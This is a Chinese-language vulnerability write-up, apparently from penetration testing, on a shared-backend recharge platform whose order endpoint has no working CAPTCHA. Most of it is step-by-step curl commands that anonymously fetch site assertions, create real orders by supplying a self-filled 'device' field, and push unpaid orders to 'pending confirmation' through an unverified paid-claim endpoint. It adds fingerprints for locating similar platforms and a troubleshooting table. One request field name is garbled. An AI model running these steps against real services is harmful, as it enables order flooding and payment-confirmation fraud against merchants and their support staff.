# 下单入口人机验证形同虚设：Turnstile 恒关闭 + action 被忽略 + device 客户端自填即可匿名建单

## 一句话结论

`GET /api/order-security/config` 恒返回 `{"action":"order_create","ready":true,"required":false,"siteKey":""}`，且 `action` 参数被服务端完全忽略（7 种取值 7/7 返回同一对象）——不是「某个场景恰好关闭」，而是多场景人机验证策略整体未实现。前端因此永远不会加载/执行 Turnstile。建单的唯一闸门是 body 里客户端自填的 `device` 字段：同一邮箱、同一 SKU，去掉 `device` → 400「下单设备信息缺失」；补上 `device:"pc"` → 201 建出真实订单。绕过建单可直接串入资金状态机：`fiat-intent` 取收款码 → `paid-claim` 无流水推进到 `pending_confirm`。

## 适用指纹

- 自研多品牌代充平台，`api.<平台域>` 统一后端；
- `GET /api/order-security/config`、`GET /api/content/site?host=<站点>`、`POST /api/orders`、`POST /api/orders/{orderNo}/fiat-intent`、`POST /api/orders/{orderNo}/paid-claim`；
- 请求头：`X-Site-Host`、`X-Site-Assertion`、`X-Order-Lookup-Token`；
- 前端 chunk 中含 `order-security/config` 与 `turnstileToken` 分支。

## 前置条件

1. 匿名取站点凭证：

```bash
API='https://api.<平台域>'; SITE='<站点域名>'
ASSERT=$(curl -sS --noproxy '*' "$API/api/content/site?host=$SITE" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["siteAssertion"])')
```

  该 assertion 为 174B 左右的 Host 声明型 JWT，payload 仅 `{v,host,exp,...}`，约 10 分钟有效，不绑会话 / IP / 客户端，可无限次匿名领取。
2. 请求头：`X-Site-Host: $SITE`、`X-Site-Assertion: $ASSERT`、`Origin: https://$SITE`。
3. 零 Cookie、零 `cf_clearance`、零 Turnstile token、零真实浏览器；`curl --noproxy '*'` 直连；步骤间隔 ≥3s（建单有 4–6s 频控，过密 429）。

## 复现步骤

### 0) 配置面：Turnstile 恒关闭且 action 被忽略（主判据 A）

```bash
curl -sS --noproxy '*' "$API/api/order-security/config"
# 200 {"success":true,"data":{"action":"order_create","ready":true,"required":false,"siteKey":""}}
```

再分别追加 `?action=order_create`、`?action=login`、`?action=admin_login`、`?action=redeem`、`?action=promoter_login`、`?action=agent_login`、以及不带 action —— 7 次响应逐字节一致，`action` 参数无任何效果。

前端 chunk 中对应逻辑：

```js
let y = await Tt("/api/order-security/config");
if (y.error || !(y.data?.ready)) return {...SERVICE_UNAVAILABLE};
if (y.data.required) {
  try { v.turnstileToken = await yW(y.data.siteKey, y.data.action, ...) }
  catch(e) { return {...TURNSTILE_FAILED} }
}
```

`required=false` 时该分支直接跳过，整条链无任何挑战。

### 1) 基线：无 device 被拦（且不是验证码错误）

```bash
curl -sS --noproxy '*' -X POST "$API/api/orders" \
  -H 'Content-Type: application/json' \
  -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $ASSERT" \
  -H "Origin: https://$SITE" \
  --data '{"email":"qa<rand>@gmail.com","password":"<6位数字>","sku":"SKU-STANDARD",
    "listingId":"LIST-000061","quantity":1,
    "soucommand execution validation":"<SITE>-web/LIST-000061",
    "locale":"zh-CN","idempotencyKey":"<uuid>"}'
# 400 {"success":false,"error":{"code":"INVALID_INPUT","message":"下单设备信息缺失，请刷新页面后重试。"}}
```

注意错误码中**没有** `TURNSTILE_FAILED` / 人机验证类错误 ⇒ 卡点只是 `device` 字段。

### 2) 仅补 device 即建单成功（主判据 B）

```bash
# 同上，仅追加 "device":"pc"
# 201 {"success":true,"data":{"order":{
#   "orderNo":"YLJ...","status":"pending_payment","productName":"...",
#   "unitPrice":"¥78","payableAmount":"¥78",
#   "redeemCode":"LIGHT-....","lookupToken":"<12位hex>",
#   "device":"pc","requestHost":"<SITE>"}}}
```

全程零 Cookie / 零 cf_clearance / 零 Turnstile token / 零浏览器。

### 3) 串到资金状态机（端到端）

```bash
# 取收款码（仍 pending_payment，不发生任何真实支付）
POST /api/orders/{orderNo}/fiat-intent  {"method":"alipay_qr"}
# → 200，paymentChannel=alipay_personal，paymentCodeImage=/api/content/pay-qr?...

# 无流水、无签名、无金额校验推进状态
POST /api/orders/{orderNo}/paid-claim  {"channel":"alipay_qr"}
# → 200 {"success":true,...}，status pending_payment→pending_confirm，
#   statusTime == paidClaimedAt == 服务器当前时间
```

`paid-claim` 侧只校验 `X-Order-Lookup-Token`（缺失/错误 → 401 `ORDER_TOKEN_REQUIRED`，这是正常的访问控制，不是漏洞），但完全不校验 tradeNo / out_trade_no / amount / sign / channel，也不向上游回查。

### 4) 交付边界（决定定级）

```bash
GET  /api/orders/{orderNo}?lite=1
POST /api/orders/{orderNo}/deliveries/reveal
POST /api/prepaid-cards/reveal
```

本例复查：`fulfillment` 恒为 `{"route":"manual","status":"manual_pending","deliveryKind":"code","deliveryAvailable":false}`；deliveries/reveal 404 `CONTENT_NOT_FOUND`。⇒ 下单入口与人机验证失守已坐实，但「0 支付→交付物」未闭环，履约卡在后台人工环节。

## 判据（五条）

1. `/api/order-security/config` 恒 `required=false` + 空 `siteKey`；
2. `action` 7/7 被忽略，返回同一对象；
3. 前端 chunk 中 `if(y.data.required){...turnstileToken...}` 分支永不进入；
4. 无 `device` → 400 且错误码无任何验证码类；补 `device:"pc"` → 201；
5. 同法 `paid-claim` → `pending_confirm`（端到端）。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 401 SITE_ASSERTION_REQUIRED | 缺 `X-Site-Host`/`X-Site-Assertion`，或过期（~10min） |
| 400「下单设备信息缺失」 | 缺 `device`（客户端自填 "pc"/"h5"） |
| 400「查询密码必须为 6 位数字」 | `password` 不是 6 位数字 |
| 429 | 建单频控 4–6s，间隔拉到 ≥3–6s |
| 404 CONTENT_NOT_FOUND（reveal） | 正常交付边界，不代表建单失败 |
| 000 / TLS EOF | 走代理，改 `--noproxy '*'` |

## 影响边界（不超卖）

- 已证实：Turnstile 多场景策略缺失、action 被忽略、`device` 是唯一建单闸门且可自填、匿名可建真实订单、可推进到 `pending_confirm`、201 即回吐 `redeemCode`/`lookupToken`。
- 未证实：0 支付取得交付物（`fulfillment` 恒 manual_pending，deliveries/reveal 404）。
- 结论定位：**下单入口人机验证与设备指纹双失效 + 未付款订单可免费进入人工确认队列**，不是「0 支付拿成品号」。可批量匿名灌单、污染订单库与客服工作量。